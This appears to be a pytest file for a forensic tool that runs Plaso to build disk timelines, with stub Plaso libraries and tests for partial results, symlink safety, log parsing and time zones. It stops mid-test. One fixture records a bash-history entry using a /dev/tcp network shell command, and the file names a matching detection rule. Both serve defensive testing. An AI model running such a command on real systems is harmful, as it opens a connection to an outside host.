"""The timeline tool must drive Plaso correctly and never pass off a failed run as a timeline."""

import bz2
import gzip
import hashlib
import io
import json
import lzma
import os
import re
import struct
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path
from types import SimpleNamespace

import pytest

# Accepts and rejects the same arguments as Plaso 20240308
FAKE_PLASO = '''#!%(python)s
import argparse, json, pathlib, sys, time

here = pathlib.Path(__file__).parent
name = pathlib.Path(__file__).name
parser = argparse.ArgumentParser(prog=name)
if "--version" in sys.argv:
    print(f"plaso - {name} version 20240308")
    sys.exit(0)
parser.add_argument("--logfile", required=True)  # Plaso otherwise writes a log to the working directory
if name in ("log2timeline", "psort"):
    parser.add_argument("--status_view", choices=["file", "linear", "none", "window"])
    parser.add_argument("--unattended", action="store_true")
if name == "log2timeline":
    parser.add_argument("--storage_file", "--storage-file", required=True)
    parser.add_argument("--parsers")
    parser.add_argument("source")
elif name == "psort":
    parser.add_argument("-o", "--output_format", "--output-format")
    parser.add_argument("-w", "--write", required=True)
    parser.add_argument("-a", "--include_all", "--include-all", action="store_true")
    parser.add_argument("storage_file")
else:
    parser.add_argument("--output_format", "--output-format")
    parser.add_argument("--sections", required=True)  # Plaso otherwise lists every file on the disk
    parser.add_argument("storage_file")
args = parser.parse_args()

hangs = (here / f"{name}.hangs").exists()
if hangs and name != "psort":
    time.sleep(20)
if (here / f"{name}.fails").exists():
    print("simulated Plaso failure")
    sys.exit(1)
events = (here / "events").read_text()
if name == "log2timeline":
    # Plaso opens this file, and some others, without a check
    from dfvfs.file_io.os_file_io import OSFile
    from plaso.engine.timeliner import EventDataTimeliner
    EventDataTimeliner()._CreateTimeZonePerPathSpec([])
    if pathlib.Path(f"{args.source}/etc/LocalTime").exists():
        time_zone = OSFile(f"{args.source}/etc/LocalTime")
        time_zone._Open()
        time_zone._file_object.read()
    pathlib.Path(args.storage_file).write_text("SQLite")
    unknown = set(args.parsers.split(",")) - set(%(parsers)r)
    if unknown:
        print("Unknown parser or plugin names in element(s):", ",".join(sorted(unknown)))
        sys.exit(1)
elif name == "psort":
    if args.output_format != "json_line":
        sys.exit(1)
    if not args.include_all:
        events = "".join(dict.fromkeys(events.splitlines(keepends=True)))
    pathlib.Path(args.write).write_text(events)
    if hangs:
        time.sleep(20)
else:
    total = len(events.splitlines())
    print(json.dumps({"sessions": {}, "storage_counters": {
        "parsers": {"total": total},
        "warnings_by_parser": json.loads((here / "warnings").read_text()),
        "warnings_by_path_spec": json.loads((here / "warned").read_text())}}))
'''

FAKE_LIBRARIES = {
    "plaso/scripts/log2timeline.py": """
import pathlib, runpy
def Main():
    runpy.run_path(str(pathlib.Path(__file__).parents[3] / "log2timeline"), run_name="__main__")
""",
    "dfvfs/file_io/os_file_io.py": """
import types
class OSFile:
    def __init__(self, location):
        self._path_spec = types.SimpleNamespace(location=location)
    def _Open(self, mode="rb"):
        self._file_object = open(self._path_spec.location, mode=mode)
""",
    "dfvfs/lib/gzipfile.py": """
class GzipMember:
    def __init__(self, parts):
        self.parts = parts  # What each read gives
        self.uncompressed_data_size = sum(map(len, parts))
        self.restarts = 0
        self.FlushCache()
    def FlushCache(self):
        self._cache, self._cache_start_offset, self._cache_end_offset = b"", None, None
        self.next_part = 0
        self.restarts += 1
    def _LoadDataIntoCache(self, offset):
        start = sum(map(len, self.parts[:self.next_part]))
        while start + len(self.parts[self.next_part]) <= offset:
            start += len(self.parts[self.next_part])
            self.next_part += 1
        self._cache = self.parts[self.next_part]
        self._cache_start_offset, self._cache_end_offset = start, start + len(self._cache)
        self.next_part += 1
    def ReadAtOffset(self, offset, size=None):
        if size == 0 or offset >= self.uncompressed_data_size:
            return b""
        if self._cache_start_offset is None:
            self._LoadDataIntoCache(offset)
        if offset > self._cache_end_offset or offset < self._cache_start_offset:  # The mistake in dfVFS
            self.FlushCache()
            self._LoadDataIntoCache(offset)
        start = offset - self._cache_start_offset
        return self._cache[start:start + size] if size else self._cache[start:]
""",
    "dfvfs/file_io/compressed_stream_io.py": """
class CompressedStream:
    _COMPRESSED_DATA_BUFFER_SIZE = 8
    def __init__(self, parts):
        self.parts = list(parts)
        self._current_offset, self._uncompressed_stream_size = 0, sum(map(len, parts))
        self._uncompressed_data, self._uncompressed_data_size, self._uncompressed_data_offset = b"", 0, 0
        self._realign_offset = True
    def get_size(self):
        return self._uncompressed_stream_size
    def _ReadCompressedData(self, read_size):
        self._uncompressed_data = self.parts.pop(0) if self.parts else b""
        self._uncompressed_data_size = len(self._uncompressed_data)
        return self._uncompressed_data_size
    def read(self, size=None):
        if self._current_offset >= self._uncompressed_stream_size:
            return b""
        if self._realign_offset:
            self._ReadCompressedData(8)
            self._realign_offset = False
        if size is None:
            size = self._uncompressed_stream_size
        size = min(size, self._uncompressed_stream_size - self._current_offset)
        data = b""
        while size > self._uncompressed_data_size:  # The mistake in dfVFS: a part of it can be used already
            data += self._uncompressed_data[self._uncompressed_data_offset:]
            rest = self._uncompressed_data_size - self._uncompressed_data_offset
            self._current_offset += rest
            size -= rest
            if self._current_offset >= self._uncompressed_stream_size:
                break
            count = self._ReadCompressedData(8)
            self._uncompressed_data_offset = 0
            if count == 0:
                break
        if size > 0:
            start = self._uncompressed_data_offset
            data += self._uncompressed_data[start:start + size]
            self._uncompressed_data_offset += size
            self._current_offset += size
        return data
""",
    "plaso/parsers/text_parser.py": """
class EncodedTextReader:
    lines, lines_size = "bad" + chr(10) + "good" + chr(10), 9
    unread = ""
    offset = 0
    def ReadLines(self):
        part, self.unread = self.unread[:2000], self.unread[2000:]
        self.lines += part
        self.lines_size += len(part)
        self.offset += len(part)
    def get_offset(self):
        return self.offset
    def ReadLine(self):
        line, _, self.lines = self.lines.partition(chr(10))
        self.lines_size += len(line) + 1  # The mistake in Plaso
        return line
class TextLogParser:
    _NON_TEXT_CHARACTERS = frozenset([chr(0), chr(29)])
""",
    "plaso/parsers/text_plugins/syslog.py": """
class Element:
    whitespace = " " + chr(10)
    def __init__(self, *exprs, expr=None):
        self.exprs, self.expr = list(exprs), expr
    def set_whitespace_chars(self, chars):
        self.whitespace = chars
class BaseSyslogTextPlugin:
    def _ParseLines(self, parser_mediator, text_reader):
        text_reader.ReadLines()
        return text_reader.lines
    def CheckRequiredFormat(self, parser_mediator, text_reader):
        return "Z" not in text_reader.lines and "?" not in text_reader.lines
class SyslogTextPlugin(BaseSyslogTextPlugin):
    body = Element()
    body.expr = Element(body)  # Such a loop is possible
    _LINE_STRUCTURES = [("line", Element(Element(), body)), ("other", body)]
class TraditionalSyslogTextPlugin(BaseSyslogTextPlugin):
    body = Element()
    _LINE_STRUCTURES = [("line", Element(body))]
""",
    "plaso/parsers/text_plugins/selinux.py": """
class SELinuxTextPlugin:
    def CheckRequiredFormat(self, parser_mediator, text_reader):
        return text_reader.lines.startswith("type=")
""",
    "plaso/parsers/systemd_journal.py": """
import lzma
from plaso.lib import errors
class SystemdJournalParser:
    _is_compact = False
    def _ParseDataObject(self, file_object, file_offset):
        if file_offset < 0:
            raise lzma.LZMAError()
        return b"AUXV=" + bytes([255])
    def _ParseEntryArrayObject(self, file_object, file_offset):
        return file_object.arrays[file_offset]
    def _ParseJournalEntry(self, file_object, file_offset):
        fields = {"real_time": file_offset}
        if file_offset < 1000:
            fields["data"] = self._is_compact, self._ParseDataObject(file_object, file_offset).decode("utf-8")
        return fields
    def _ParseEntryObjectOffsets(self, file_object, file_offset):
        array = self._ParseEntryArrayObject(file_object, file_offset)
        return array.entry_object_offsets
    def ParseFileObject(self, parser_mediator, file_object):
        for offset in self._ParseEntryObjectOffsets(file_object, 1):
            if offset == 0:
                continue
            try:
                entry = self._ParseJournalEntry(file_object, offset)
            except errors.ParseError:
                parser_mediator.ProduceExtractionWarning("Unable to parse journal entry")
                return
            parser_mediator.ProduceEventData(entry)
        self._is_compact = True
""",
    "plaso/multi_process/extraction_process.py": """
class ExtractionWorkerProcess:
    _abort = False
    def _ProcessPathSpec(self, extraction_worker, parser_mediator, path_spec):
        extraction_worker(self)
""",
    "plaso/parsers/pls_recall.py": """
class PlsRecallParser:
    def _VerifyFirstRecord(self, parser_mediator, pls_record):
        return int(pls_record) > 0
""",
    "plaso/parsers/opera.py": """
from urllib import parse
class OperaGlobalHistoryParser:
    def _IsValidUrl(self, url):
        return parse.urlparse(url).scheme == "http"
""",
    "plaso/parsers/utmp.py": """
class UtmpParser:
    def ParseFileObject(self, parser_mediator, file_object):
        size = file_object.get_size()
        file_object.seek(0)
        return size, file_object.read()
""",
    "plaso/preprocessors/interface.py": """
class FileArtifactPreprocessorPlugin:
    def _ParseFileEntry(self, mediator, file_entry):
        if isinstance(file_entry, list):
            file_entry.items()
        file_entry.decode("utf-8")
""",
    "plaso/engine/timeliner.py": """
class EventDataTimeliner:
    def _CreateTimeZonePerPathSpec(self, system_configurations):
        pass
    def _GetTimeZoneByPathSpec(self, path_spec):
        return None  # The mistake in Plaso
    def _GetEvent(self, storage_writer, event_data, event_data_stream, date_time, description):
        return date_time + 1
    def _ProduceTimeliningWarning(self, storage_writer, event_data, message):
        storage_writer.append(message)
""",
    "dfdatetime/interface.py": """
class DateTimeValues:
    def GetPlasoTimestamp(self):
        raise ValueError("Unable to round normalized timestamp")
""",
    "dfdatetime/semantic_time.py": """
def InvalidTime():
    return 0
""",
    "plaso/lib/errors.py": """
class PreProcessFail(Exception): pass
class ParseError(Exception): pass
""",
}

VALID_PARSERS = [
    "linux", "utmp", "text/syslog", "text/syslog_traditional", "text/bash_history",
    "text/zsh_extended_history", "text/aws_elb_access", "sqlite", "filestat", "chrome_cache",
    "firefox_cache", "jsonl/docker_container_log", "winevt", "winevtx", "winreg",
]

SHELL = {
    "data_type": "bash:history:entry",
    "message": "Command executed: bash -c 'cat < /dev/tcp/192.0.2.1/4444'",
    "timestamp": 1700000000000000,
    "filename": "/mnt/evidence/root/.bash_history",
}


@pytest.fixture
def plaso(tmp_path, monkeypatch, make_tool):
    """Returns run(events, failing): the tool's result with a stand-in Plaso on PATH."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for name in ("log2timeline", "psort", "pinfo"):
        script = bin_dir / name
        script.write_text(FAKE_PLASO % {"python": sys.executable, "parsers": VALID_PARSERS})
        script.chmod(0o755)
    monkeypatch.setenv("PATH", str(bin_dir))
    for name, text in FAKE_LIBRARIES.items():
        library = bin_dir / "lib" / name
        library.parent.mkdir(parents=True, exist_ok=True)
        library.write_text(text)
    monkeypatch.setenv("PYTHONPATH", str(bin_dir / "lib"))

    def run(
        events=(SHELL,), failing=None, hanging=None, warnings=None, warned="/mnt/evidence/x",
        prepare=lambda tool: None, time_limits=(),
    ):
        (bin_dir / "events").write_text(
            "".join((e if isinstance(e, str) else json.dumps(e)) + "\n" for e in events)
        )
        (bin_dir / "warnings").write_text(json.dumps(warnings or {}))
        (bin_dir / "warned").write_text(json.dumps({f"type: OS, location: {warned}\n": 1}))
        if failing:
            (bin_dir / f"{failing}.fails").touch()
        tool, module = make_tool("log2timeline")
        if hanging:
            (bin_dir / f"{hanging}.hangs").touch()
            monkeypatch.setitem(module.TIME_LIMITS, hanging, 0.5)
            if hanging == "psort":  # It also gets the time that the extraction did not use
                monkeypatch.setitem(module.TIME_LIMITS, "log2timeline", 3)
        for name, limit in dict(time_limits).items():
            monkeypatch.setitem(module.TIME_LIMITS, name, limit)
        output = tmp_path / "output"
        output.mkdir()
        tool._plaso_file = str(output / "case-1.plaso")
        tool._timeline_file = str(output / "case-1_timeline.json")
        prepare(tool)
        return tool.run()

    return run


def uploaded(aws):
    return {Path(key).name for key in aws.uploads}


def test_a_timeline_is_extracted_and_analyzed(plaso, aws):
    result = plaso()
    assert result.status == "success"
    assert result.metadata["events_extracted"] == 1
    assert result.tool_version == "20240308"
    assert [f.rule_name for f in result.findings] == ["suspicious-/dev/tcp/"]
    assert {"timeline.plaso", "timeline.json"} <= uploaded(aws)


def test_files_a_parser_rejected_are_counted_and_listed(plaso, aws):
    # Common on healthy disks, where many files only resemble a known format
    result = plaso(warnings={"utmp": 3})
    assert (result.status, result.errors_count) == ("success", 0)
    assert result.metadata["extraction_warnings"] == 3
    listed = json.loads(aws.uploads["cases/case-1/log2timeline/raw/extraction_warnings.json"])
    assert listed["warnings_by_path_spec"] == {"type: OS, location: /mnt/evidence/x\n": 1}


@pytest.mark.parametrize("no_parser", ["", "null"])
def test_files_plaso_could_not_process_make_the_result_partial(no_parser, plaso):
    # Plaso names no parser when it could not open a file ("") or its worker died on one ("null")
    result = plaso(warnings={no_parser: 2, "utmp": 3})
    assert (result.status, result.errors_count) == ("partial", 2)


@pytest.mark.parametrize("kind", ["pipe", "socket", "character_device", "block_device"])
@pytest.mark.parametrize("path", ["etc/ssh/sshd_config.d/x.conf", "var/log/auth.log", "root/.bash_history"])
def test_a_special_file_in_place_of_evidence_makes_the_result_partial(plaso, disk, kind, path):
    # Plaso lists it like a file, several times, but does not read it
    event = {"data_type": "fs:stat", "file_entry_type": kind, "filename": f"{disk}/{path}", "message": "x"}
    result = plaso(events=[SHELL, event, event])
    assert (result.status, result.errors_count, len(result.findings)) == ("partial", 1, 1)
    assert result.metadata["special_files"] == [f"/{path}"]


def test_a_pipe_behind_links_in_place_of_settings_makes_the_result_partial(plaso, disk):
    (disk / "etc/ssh").mkdir(parents=True)
    (disk / "data").mkdir()
    for name in ("p", "q"):
        os.mkfifo(disk / "data" / name)
    (disk / "data/a").symlink_to("p")
    (disk / "etc/ssh/sshd_config").symlink_to("/data/a")
    (disk / "etc/x").symlink_to("/run/x")  # Only the running host knew where this one led
    entries = [("pipe", "data/p"), ("pipe", "data/q"), ("link", "data/a"), ("link", "etc/ssh/sshd_config")]
    events = [
        {"data_type": "fs:stat", "file_entry_type": kind, "filename": f"{disk}/{path}", "message": "x"}
        for kind, path in [*entries, ("link", "etc/x")]
    ]
    result = plaso(events=events)
    assert (result.status, result.metadata["special_files"]) == ("partial", ["/data/p"])


@pytest.mark.parametrize("link, pipe", [("x\n.sh", "p"), ("x.sh", "a\nb"), ("x\x9f.sh", "p")])
def test_names_that_plaso_writes_in_another_way_do_not_hide_a_pipe(plaso, disk, link, pipe):
    (disk / "etc/profile.d").mkdir(parents=True)
    (disk / "srv").mkdir()
    os.mkfifo(disk / "srv" / pipe)
    (disk / "etc/profile.d" / link).symlink_to(f"/srv/{pipe}")
    escaped = str.maketrans({"\n": "\\x0a", "\x9f": "\\x9f"})
    # The names in Plaso's text can also be those of other files
    for path in (disk / "etc/profile.d" / link.translate(escaped), disk / "srv" / pipe.translate(escaped)):
        if not os.path.lexists(path):
            path.touch()
    events = [
        {"data_type": "fs:stat", "file_entry_type": kind, "filename": f"{disk}/{path}".translate(escaped), "message": "x"}
        for kind, path in (("link", f"etc/profile.d/{link}"), ("pipe", f"srv/{pipe}"))
    ]
    result = plaso(events=events)
    assert (result.status, result.metadata["special_files"]) == ("partial", [f"/srv/{pipe}"])


def test_following_the_links_ends_in_time(plaso, disk, monkeypatch):
    event = {"data_type": "fs:stat", "file_entry_type": "pipe", "filename": f"{disk}/data/p", "message": "x"}

    def prepare(tool):
        monkeypatch.setattr(sys.modules[type(tool).__module__], "LINK_TIME_LIMIT", -1, raising=False)

    result = plaso(events=[event], prepare=prepare)
    assert result.status == "partial"
    assert "time limit" in "".join(result.metadata["not_analyzed"].values())


@pytest.mark.parametrize(
    "kind, path",
    [
        ("pipe", "dev/initctl"),
        ("file", "etc/passwd"),
        ("link", "etc/mtab"),
        ("directory", "etc/ssh"),
        ("socket", "home/a/.ssh/agent/s.Ab12.sshd.Cd34"),
    ],
)
def test_the_files_of_an_ordinary_system_do_not_make_the_result_partial(plaso, disk, kind, path):
    event = {"data_type": "fs:stat", "file_entry_type": kind, "filename": f"{disk}/{path}", "message": "x"}
    result = plaso(events=[event])
    assert (result.status, result.metadata["special_files"]) == ("success", [])


@pytest.mark.parametrize("number, status", [(0, "success"), (259, "partial")])
def test_a_file_that_a_container_layer_removed_is_not_an_error(plaso, disk, number, status):
    # Plaso does not tell the number of the device
    path = "var/lib/docker/overlay2/0a/diff/root/.ssh/id_rsa"

    def prepare(tool):
        entry = SimpleNamespace(special_type="character_device" if number else "removal_mark")
        tool.reader.stat = {f"/{path}": entry}.__getitem__

    event = {"data_type": "fs:stat", "file_entry_type": "character_device", "filename": f"{disk}/{path}"}
    assert plaso(events=[event], prepare=prepare).status == status


@pytest.fixture
def launcher(plaso, tmp_path, monkeypatch, make_tool):
    """The module that starts Plaso and corrects mistakes of it."""
    make_tool("log2timeline")
    monkeypatch.setattr(sys, "argv", sys.argv)
    monkeypatch.syspath_prepend(str(tmp_path / "bin" / "lib"))
    from tools import run_log2timeline

    yield run_log2timeline
    for name in [name for name in sys.modules if name.split(".")[0] in ("plaso", "dfvfs", "dfdatetime", "log_files")]:
        del sys.modules[name]


@pytest.mark.parametrize("target", ["{outside}", "../../../outside", "real"], ids=["absolute", "relative", "on the disk"])
@pytest.mark.parametrize("path", ["home/a/History-wal", "home/linked/History-wal"])
def test_plaso_does_not_open_what_is_behind_a_link(launcher, disk, tmp_path, path, target):
    # It opens the files next to a database by their names, and would read those of the container
    (tmp_path / "outside").write_bytes(b"secret of the container")
    (disk / "home/a").mkdir(parents=True)
    (disk / "home/a/real").write_bytes(b"other file")
    (disk / "home/a/History-wal").symlink_to(target.format(outside=tmp_path / "outside"))
    (disk / "home/linked").symlink_to("a")
    launcher.sys.argv = ["log2timeline", str(disk)]
    file = launcher.os_file_io.OSFile(str(disk / path))
    file._Open()
    assert file._file_object.read() == b""
    assert file._size == 0


def test_plaso_opens_files_on_a_disk_that_is_mounted_behind_a_link(launcher, disk, tmp_path):
    (disk / "file").write_bytes(b"content")
    (tmp_path / "mount").symlink_to(disk)
    launcher.sys.argv = ["log2timeline", f"{tmp_path}/mount/"]
    file = launcher.os_file_io.OSFile(f"{tmp_path}/mount/file")
    file._Open()
    assert file._file_object.read() == b"content"


def test_plaso_does_not_stop_after_lines_that_it_rejected(launcher):
    # It would take its buffer for full after some of them, and end after the first MB
    reader = launcher.text_parser.EncodedTextReader()
    assert (reader.ReadLine(), reader.lines_size) == ("bad", 5)


def test_a_large_hole_does_not_end_a_log(launcher):
    # Plaso ends a log if only an empty line is left of what it read last
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size, reader.unread = "\n", 1, "\0" * 9000 + "good\n"
    assert launcher.syslog.SyslogTextPlugin()._ParseLines(None, reader).strip() == "good"
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size, reader.unread = "\n", 1, "good\n"
    assert (reader.ReadLine(), reader.lines, reader.lines_size) == ("", "good\n", 5)
    assert (reader.ReadLine(), reader.lines, reader.lines_size) == ("good", "", 0)


PARTS = [b"abcde", b"fgh", b"ijklmno", b"p"]  # What dfVFS decompresses at once


@pytest.mark.parametrize("size", [1, 2, 3, 5, 7, 16, 99])
def test_large_compressed_logs_are_read_to_their_end(launcher, size):
    # dfVFS ended a gzip file after 16 MB, and left out parts of others after 8 MB
    member = launcher.gzipfile.GzipMember(PARTS)
    data = b""
    while part := member.ReadAtOffset(len(data), size):
        data += part
    assert (data, member.restarts) == (b"".join(PARTS), 1)  # Starting again for each part takes too long
    stream = launcher.compressed_stream_io.CompressedStream(PARTS)
    assert b"".join(iter(lambda: stream.read(size), b"")) == b"".join(PARTS)


def test_a_whole_compressed_file_can_be_read_at_once(launcher):
    stream = launcher.compressed_stream_io.CompressedStream(PARTS)
    assert (stream.read(3), stream.read(), stream.read()) == (b"abc", b"defghijklmnop", b"")


def test_plaso_reads_what_the_package_manager_of_suse_logs(launcher):
    # Its grammar does not allow the brackets, and it ends a log after more than 20 such lines
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size, reader.unread = "h [RPM", 6, "][5]: install [RPM][5]\n"
    reader.ReadLines()
    assert (reader.lines, reader.lines_size) == ("h RPM[5]: install RPM[5]\n", 25)


def test_an_empty_message_does_not_take_the_next_line(launcher):
    # Plaso skipped the end of the line like a blank
    for plugin in (launcher.syslog.SyslogTextPlugin, launcher.syslog.TraditionalSyslogTextPlugin):
        line = plugin._LINE_STRUCTURES[0][1]
        assert {line.whitespace, line.exprs[0].whitespace, plugin.body.whitespace} == {" \t"}


ISO_LINES = {
    # A line of a host that sent it to this one keeps the precision and "Z" of that host
    "2026-01-01T03:00:01.123Z web1 sshd[7]: x": "2026-01-01T03:00:01.123000+00:00 web1 sshd[7]: x",
    "2026-01-01T03:00:01+02:00 web1 sshd[7]: x": "2026-01-01T03:00:01.000000+02:00 web1 sshd[7]: x",
    "2026-01-01T03:00:01.123456789-02:00 a b: x": "2026-01-01T03:00:01.123456-02:00 a b: x",
    "2026-01-01T03:00:01.123456+00:00 a b: x": "2026-01-01T03:00:01.123456+00:00 a b: x",
    "<34>1 2026-01-01T03:00:01.5Z h sshd 7 - x": "<34>1 2026-01-01T03:00:01.500000+00:00 h sshd 7 - x",
    "\0\0\0": "",  # A host that lost power can leave these in the middle of a line
    "x\0\0\0" "2026-01-01T03:00:01Z a b: x": "x\n2026-01-01T03:00:01.000000+00:00 a b: x",
    "at 2026-01-01T03:00:01Z x": "at 2026-01-01T03:00:01Z x",
    "2026-01-01T03:00:01Zx": "2026-01-01T03:00:01Zx",
}


LOGIN = "h sshd[1]: Accepted password for root from 192.0.2.7 port 22 ssh2\n"
TIMES = ["Jan  1 00:00:01 ", "2026-01-01T00:00:01.123456+00:00 ", "2026-01-01T00:00:01Z ", "<34>1 2026-01-01T00:00:01.5+01:00 "]


@pytest.mark.parametrize("start, is_reported", [
    *((time, False) for time in TIMES),
    *(("\0" * 5 + time, False) for time in TIMES),
    ("\n\n \n" + TIMES[0], False),
    (TIMES[0] + "h x: a hole in the middle" + "\0" * 5, False),
    (" " + TIMES[0], True),
    ("\0 " + TIMES[0], True),
    ("<38>" + TIMES[0], True),
    ("2026-01-01T00:00:01+0000 ", True),
    ("2026-01-01T00:00:01,123+00:00 ", True),
    ("2026 Jan  1 00:00:01 ", True),
    ("", True),
])
def test_a_line_without_a_time_in_a_system_log_is_recorded(launcher, start, is_reported):
    # Plaso adds it to the message before it, where nobody finds a login
    warnings = []
    mediator = SimpleNamespace(ProduceExtractionWarning=warnings.append)
    for before, unread in (("", ""), (TIMES[0] + LOGIN, ""), (TIMES[0] + LOGIN, "x")):
        reader = launcher.text_parser.EncodedTextReader()
        reader.lines = TIMES[0] + LOGIN + before
        reader.lines_size = len(reader.lines)
        reader.unread = start + LOGIN + (TIMES[0] + LOGIN) * (100 if unread else 0)
        warnings.clear()
        launcher.syslog.SyslogTextPlugin()._ParseLines(mediator, reader)
        reader.ReadLines()
        assert len(warnings) == is_reported


def test_a_short_line_without_a_time_at_the_end_is_recorded(launcher):
    warnings = []
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size = f"{TIMES[0]}{LOGIN} {TIMES[0]}h su: x\n", 1
    launcher.syslog.SyslogTextPlugin()._ParseLines(SimpleNamespace(ProduceExtractionWarning=warnings.append), reader)
    assert len(warnings) == 1


def test_a_time_at_the_end_of_what_was_read_is_not_an_error(launcher):
    warnings = []
    for size in range(1900, 2000):  # Plaso reads 2000 characters here
        reader = launcher.text_parser.EncodedTextReader()
        reader.lines = TIMES[0] + LOGIN
        reader.lines_size = len(reader.lines)
        reader.unread = TIMES[1] + "x" * (size - len(TIMES[1]) - 6) + "\n" + "\0" * 5 + (TIMES[1] + LOGIN) * 3
        launcher.syslog.SyslogTextPlugin()._ParseLines(SimpleNamespace(ProduceExtractionWarning=warnings.append), reader)
        reader.ReadLines()
        assert warnings == []
        assert reader.lines.count("\n" + TIMES[1]) == 4 - (size == 0)


def test_many_lines_without_a_time_do_not_take_long(launcher):
    started = time.monotonic()
    for text in ("\n" * 200_000, " " * 200_000, "\n \t" * 70_000, "\0" * 200_000, "\0x" * 100_000, "\nx" * 100_000):
        reader = launcher.text_parser.EncodedTextReader()
        reader.lines, reader.lines_size = TIMES[0] + LOGIN + text, 1
        launcher.syslog.SyslogTextPlugin()._ParseLines(SimpleNamespace(ProduceExtractionWarning=lambda message: None), reader)
    assert time.monotonic() - started < 3


@pytest.mark.parametrize("name", ["SyslogTextPlugin", "TraditionalSyslogTextPlugin"])
def test_plaso_finds_lines_with_any_iso_time_in_a_system_log(launcher, name):
    # It added those that it does not know to the message before them
    first, *others = ISO_LINES
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size, reader.unread = first + "\n", len(first) + 1, "\n".join(others)
    lines = getattr(launcher.syslog, name)()._ParseLines(SimpleNamespace(ProduceExtractionWarning=lambda message: None), reader)
    assert (lines, reader.lines_size) == ("\n".join(ISO_LINES.values()), len(lines))
    # Other logs keep theirs
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size, reader.unread = "", 0, first
    reader.ReadLines()
    assert reader.lines == first


@pytest.mark.parametrize("line, accepted, corrected", [
    ("2026-01-01T03:00:01.123Z web1 sshd[7]: x", True, "2026-01-01T03:00:01.123000+00:00 web1 sshd[7]: x"),
    ("<34>1 2026-01-01T03:00:01.123Z h sshd 7 - x", True, "<34>1 2026-01-01T03:00:01.123000+00:00 h sshd 7 - x"),
    ("2026-01-01T03:00:01.123Z web1 sshd[7]: ?", False, None),  # Another parser may know it
    ("2026-01-01T03:00:01.123Z my-loadbalancer 192.0.2.1:2817 10.0.0.1:80 0.1 GET", False, None),  # Of AWS
])
def test_the_first_line_of_a_system_log_can_be_of_another_host(launcher, line, accepted, corrected):
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size = line, len(line)
    assert launcher.syslog.SyslogTextPlugin().CheckRequiredFormat(None, reader) == accepted
    assert (reader.lines, reader.lines_size) == (corrected or line, len(corrected or line))


# What a file for New York ends with. It says when summer time begins and ends.
NEW_YORK = (b"TZif2" + bytes(39)) * 2 + b"\nEST5EDT,M3.2.0,M11.1.0\n"


@pytest.mark.parametrize("make, summer, winter", [
    (lambda path: path.symlink_to("/usr/share/zoneinfo/America/New_York"), -4, -5),
    (lambda path: path.symlink_to("../usr/share/zoneinfo/posix/Asia/Tokyo"), 9, 9),
    (lambda path: path.symlink_to("/usr/share/zoneinfo//America/./New_York"), -4, -5),
    (lambda path: path.symlink_to("/usr/share/zoneinfo/UTC"), 0, 0),
    (lambda path: path.symlink_to("/usr/share/zoneinfo/Etc/UTC"), 0, 0),
    (lambda path: path.write_bytes(NEW_YORK), -4, -5),
    (lambda path: None, 0, 0),  # Linux then uses UTC
], ids=["link", "relative link", "unusual link", "UTC", "Etc/UTC", "file", "missing"])
def test_times_without_a_zone_are_in_that_of_the_host(launcher, disk, capsys, make, summer, winter):
    (disk / "etc").mkdir()
    make(disk / "etc/localtime")
    launcher.sys.argv = ["log2timeline", str(disk)]
    timeliner = launcher.timeliner.EventDataTimeliner()
    timeliner._CreateTimeZonePerPathSpec([])
    zone = timeliner._GetTimeZoneByPathSpec(SimpleNamespace(parent=None))
    offsets = [
        zone.utcoffset(datetime(2025, month, 1), is_dst=False).total_seconds() / 3600 if zone else 0 for month in (7, 12)
    ]
    assert (offsets, capsys.readouterr().out) == ([summer, winter], "")


@pytest.mark.parametrize("make", [
    lambda path: path.symlink_to("/data/zone"),
    lambda path: path.symlink_to("/usr/share/zoneinfo/Mars/Base"),
    lambda path: path.write_bytes(b"x"),
    lambda path: path.mkdir(),
    lambda path: path.write_bytes(NEW_YORK[:-1]),  # Python would wait for its end forever
    lambda path: path.write_bytes(NEW_YORK + b"x"),
    lambda path: path.write_bytes(NEW_YORK[:-1] + b" " * 2 * 1024 * 1024),
    # One type of time, 25 hours from UTC
    lambda path: path.write_bytes(b"TZif" + bytes(16) + struct.pack(">6l", 0, 0, 0, 0, 1, 1) + struct.pack(">lBB", 90_000, 0, 0) + b"\0"),
], ids=["other link", "unknown zone", "damaged", "directory", "cut", "longer", "too large", "impossible"])
def test_a_time_zone_that_is_not_known_is_reported(plaso, disk, make):
    (disk / "etc").mkdir()
    make(disk / "etc/localtime")
    result = plaso()
    assert (result.status, list(result.metadata["not_analyzed"])) == ("partial", ["/etc/localtime"])


@pytest.mark.parametrize("make", [
    lambda path: path.symlink_to("/usr/share/zoneinfo/America/New_York"),
    lambda path: path.symlink_to("/usr/share/zoneinfo/Europe/Berlin"),
    lambda path: path.write_bytes(NEW_YORK),
])
def test_a_time_at_the_end_of_the_calendar_does_not_end_the_extraction(launcher, disk, make):
    # Any user can write one to a file
    (disk / "etc").mkdir()
    make(disk / "etc/localtime")
    zone = launcher.find_time_zone(str(disk))
    for moment in (datetime.min, datetime.max):
        assert abs(zone.utcoffset(moment, is_dst=False).total_seconds()) < 86400


def test_an_event_that_plaso_cannot_convert_does_not_end_the_extraction(launcher):
    warnings = []
    timeliner = launcher.timeliner.EventDataTimeliner()
    assert timeliner._GetEvent(warnings, None, None, "x", "Modified") == 1
    assert len(warnings) == 1


def test_the_time_zone_of_the_container_is_not_used(plaso, disk):
    (disk / "etc").symlink_to("/usr")
    assert list(plaso().metadata["not_analyzed"]) == ["/etc/localtime"]


def test_plaso_does_not_take_an_audit_log_for_a_binary_file(launcher):
    # auditd separates the names that it adds to a line with this character
    assert launcher.text_parser.TextLogParser._NON_TEXT_CHARACTERS == {"\0"}


@pytest.mark.parametrize("line, accepted", [
    ("type=LOGIN msg=audit(1.2:3): x", True),
    ("node=ip-10-0-0-1.example type=LOGIN msg=audit(1.2:3): x", True),
    ("node=x something type=LOGIN", False),
    ("x\nnode=x type=LOGIN", False),
])
def test_an_audit_log_with_the_name_of_the_host_is_accepted(launcher, line, accepted):
    # Security baselines ask for name_format in auditd.conf
    reader = launcher.text_parser.EncodedTextReader()
    reader.lines, reader.lines_size = line, len(line)
